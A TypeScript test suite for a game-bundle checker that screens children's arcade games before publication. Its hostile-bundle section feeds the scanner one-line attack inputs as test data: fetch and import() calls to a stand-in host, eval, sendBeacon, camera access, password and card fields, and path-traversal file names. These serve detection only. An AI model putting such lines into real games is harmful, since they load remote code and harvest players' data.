// What happens to a game's files before anybody outside the family could publish one: the automatic check. Who may say yes to what: test/sim/studio-review.sim.test.ts.
// `hostile` breaks every rule once, in words only: none of it runs here. What the browser does to code that tries is in e2e/hostile.spec.ts.
import { describe, expect, it } from "vitest";
import { execFileSync } from "node:child_process";
import { createHash } from "node:crypto";
import fs from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { LIBRARIES } from "../src/lib/arcade-libs";
import { loadBundles } from "../src/lib/arcade-manifest";
import { readFolder, releaseOf, type Files } from "../src/lib/arcade-release";
import { checkBundle, LIMITS } from "../src/lib/bundle-check";

const ARCADE = fileURLToPath(new URL("../public/arcade", import.meta.url)), template = () => readFolder(path.join(ARCADE, "_template"));
const withFiles = (f: Files, more: Record<string, string | Buffer>) => new Map([...f, ...Object.entries(more).map(([k, v]) => [k, Buffer.from(v as string)] as const)]);
const manifest = (change: (m: any) => void) => { const m = JSON.parse(template().get("game.json")!.toString()); change(m); return { "game.json": JSON.stringify(m) }; };
const rules = (more: Record<string, string | Buffer>, list: "refused" | "look" = "refused") => [...new Set(checkBundle(withFiles(template(), more), "my-game")[list].map((f) => f.rule))];

describe("games we made", () => {
  it("the starter is accepted, with nothing for a person to look at", () => { const r = checkBundle(template(), "my-game"); expect(r).toEqual({ release: releaseOf(template()), refused: [], look: [] }); });
  it("our own isolated games break no rule once they say what a maker must say", () => {
    const ours = loadBundles(ARCADE).filter((b) => b.isolated && !b.storage && !b.capabilities.connect.length); // (older ones were written for localStorage, or have a server)
    expect(ours.length).toBeGreaterThan(2);
    for (const b of ours) {
      const files = readFolder(path.join(ARCADE, b.id)), m = JSON.parse(files.get("game.json")!.toString());
      Object.assign(m.entries[0], { minAge: 7, controls: "Arrow keys", cover: "cover.svg", ...m.entries[0] });
      expect(checkBundle(withFiles(files, { "cover.svg": "<svg/>", "game.json": JSON.stringify(m) }), b.id).refused, b.id).toEqual([]);
    }
  });
  it("the command says so, and its exit code", () => {
    const run = (dir: string) => { try { return { code: 0, out: execFileSync("node", ["scripts/check-bundle.mjs", dir], { encoding: "utf8", stdio: "pipe", cwd: path.join(ARCADE, "../..") }) }; } catch (e: any) { return { code: e.status, out: e.stdout as string }; } };
    const dir = fs.mkdtempSync(path.join(fs.realpathSync(process.env.TMPDIR ?? "/tmp"), "b-")), at = path.join(dir, "my-game");
    try {
      fs.cpSync(path.join(ARCADE, "_template"), at, { recursive: true }); expect(run(at)).toEqual({ code: 0, out: expect.stringContaining(releaseOf(template())) });
      fs.writeFileSync(path.join(at, "more.js"), "x();\neval('1')"); const r = run(at); expect(r.code).toBe(1); expect(r.out).toContain("more.js:2  code-from-text");
    } finally { fs.rmSync(dir, { recursive: true }); }
  });
});

describe("shared libraries", () => {
  it("every one is here, is what the list says, and comes with its licence", () => {
    for (const l of LIBRARIES) {
      const file = path.join(ARCADE, "..", l.src), data = fs.readFileSync(file);
      expect([l.src, createHash("sha256").update(data).digest("hex"), data.length]).toEqual([l.src, l.sha256, l.bytes]);   // different? A new version gets a new folder: games that are out there load this one
      expect(fs.existsSync(path.join(path.dirname(file), "LICENSE.txt")), l.src).toBe(true); if (l.after) expect(LIBRARIES.map((x) => x.src)).toContain(l.after);
    }
    const there = fs.readdirSync(path.join(ARCADE, "_lib"), { recursive: true, encoding: "utf8" }).filter((f) => f.endsWith("js")).map((f) => `/arcade/_lib/${f}`); expect(there.sort()).toEqual(LIBRARIES.map((l) => l.src).sort());
  });
  it("a game may load one, and not one that is not there", () => {
    expect(rules({ "a.js": 'load("/arcade/_lib/three-0.128.0/three.min.js")' })).toEqual([]);
    expect(rules({ "a.js": 'load("/arcade/_lib/three-0.128.0/three.js"); load("/arcade/_lib/")' })).toEqual(["no-such-library"]);
  });
});

describe("a hostile bundle is refused", () => {
  const CODE: [string, string[]][] = [
    ["outside-address", ["fetch('https://elsewhere.example/x')", 'new WebSocket("wss://elsewhere.example")', "import(`//elsewhere.example/a.js`)"]],
    ["code-from-text", ["eval(a)", "new Function('return 1')", "setTimeout('go()', 9)"]],
    ["player-to-player", ["new RTCPeerConnection()", "new webkitRTCPeerConnection()", "new WebTransport(a)"]],
    ["background-code", ["navigator.serviceWorker.register(a)", "new SharedWorker(a)"]],
    ["own-storage", ["document.cookie = 'a'", "localStorage.x = 1", "indexedDB.open('a')"]],
    ["leaves-the-page", ["window.open(a)", "top.location = a", "parent.location.href = a"]],
    ["page-in-a-page", ["document.createElement('iframe')"]],
    ["device", ["navigator.mediaDevices.getUserMedia({ video: true })", "navigator.geolocation.watchPosition(a)", "navigator.sendBeacon(a)"]],
  ];
  it.each(CODE)("%s", (rule, lines) => { for (const l of lines) { expect(rules({ "a.js": l }), l).toContain(rule); expect(rules({ "b.html": `<p>\n<script>${l}</script>` }), l).toContain(rule); } });
  it.each([
    ["outside-address", '<img src="//elsewhere.example/p.png">'], ["outside-address", "<style>a{background:url(https://elsewhere.example/p.png)}</style>"], ["leaves-the-page", '<a target="_blank">x</a>'],
    ["leaves-the-page", '<meta http-equiv="refresh" content="0">'], ["page-in-a-page", '<base href="/x/">'], ["page-in-a-page", "<iframe srcdoc=a>"], ["asks-for-secrets", "<input type=password>"], ["asks-for-secrets", '<input autocomplete="cc-number">'],
  ])("%s in a page: %s", (rule, html) => { expect(rules({ "b.html": html })).toContain(rule); });
  it("files that are not what they say, or have no business here", () => {
    for (const [name, body, rule] of [["a.png", "<script>1</script>", "not-what-it-says"], ["a.js", Buffer.from([0xff, 0xfe, 0]), "not-what-it-says"], ["a.exe", "MZ", "file-type"], ["a.zip", "PK", "file-type"], ["Makefile", "x", "file-type"],
      ["a.svg", "<svg onload='x()'/>", "code-in-a-picture"], ["a.svg", "<svg><script/></svg>", "code-in-a-picture"], ["../a.js", "1", "file-name"], ["/a.js", "1", "file-name"], [".env.js", "1", "file-name"], ["a/../../b.js", "1", "file-name"], ["INDEX.html", "1", "file-name"], ["a\\b.js", "1", "file-name"]] as const)
      expect(rules({ [name]: body }), name).toContain(rule);
    expect(rules({ "big.txt": Buffer.alloc(LIMITS.file + 1, "a") })).toContain("too-big");
    expect(rules(Object.fromEntries(Array.from({ length: LIMITS.files }, (_, i) => [`f${i}.txt`, "a"])))).toContain("too-many-files");
  });
  it("a game.json that asks for more than a game from outside gets", () => {
    const changes: ((m: any) => void)[] = [(m) => delete m.isolated, (m) => { m.capabilities = { connect: ["wss://a.example"] }; }, (m) => { m.capabilities = { peer: true }; }, (m) => { m.capabilities = { rooms: ["a"] }; }, (m) => { m.capabilities = { camera: true }; },
      (m) => { m.rewards = { purchases: true }; }, (m) => { m.rewards = { purchases: true, random: true }; }, (m) => { m.checks = { rounds: "none" }; }, (m) => { m.sharesBuildWith = ["flappy"]; }, (m) => { m.sneaky = 1; }, (m) => { m.entries[0].slug = "flappy"; },
      (m) => { m.entries[0].boards = [{ id: "flappy" }]; }, (m) => { m.entries[0].path = "../flappy/index.html"; }, (m) => { m.entries[0].path = "other.html"; }, (m) => delete m.entries[0].minAge, (m) => delete m.entries[0].cover, (m) => delete m.schema];
    for (const c of changes) expect(rules(manifest(c)), String(c)).toContain("game.json");
    for (const text of ["", "{", "[]", "null"]) expect(rules({ "game.json": text }), text).toContain("game.json");
    const none = template(); none.delete("game.json"); expect(checkBundle(none, "my-game").refused.map((f) => f.rule)).toContain("game.json");
  });
  it("a game that leaves out the learning loop", () => {
    const page = template().get("index.html")!.toString();
    expect(rules({ "index.html": page.replace(/<script src="\/arcade\/_sdk\/rounds.js".*/, "") })).toContain("learning-loop"); expect(rules({ "index.html": page.replace(/MGRounds\.end\(\)/g, "0") })).toContain("learning-loop");
  });
  it("what a program cannot judge is put in front of a person, with the line", () => {
    for (const [text, rule] of [["if (location.pathname.includes('/d/')) nice()", "knows-where"], ["a = '\\x68\\x74\\x74\\x70\\x73\\x3a'", "disguised"], ["self['RTCPeer' + 'Connection']", "disguised"], ["atob(a)", "disguised"], ["say('Buy now!')", "money"], ["// a mystery egg", "chance"], ["prompt('Name?')", "typing"], ["x".repeat(2001), "squeezed"], ["// see https://elsewhere.example/licence", "address-in-text"]])
      expect(rules({ "a.js": text }, "look"), text).toContain(rule);
    expect(checkBundle(withFiles(template(), { "a.js": "1;\n2;\natob(a)" }), "my-game").look).toEqual([expect.objectContaining({ file: "a.js", line: 3 })]);
    expect(rules(manifest((m) => { m.rewards = { random: true }; }), "look")).toContain("chance"); expect(rules({ "other.html": "<p>" }, "look")).toContain("extra-page");
    expect(rules({ "a.js": "ns = 'http://www.w3.org/2000/svg'" })).toEqual([]);
  });
});
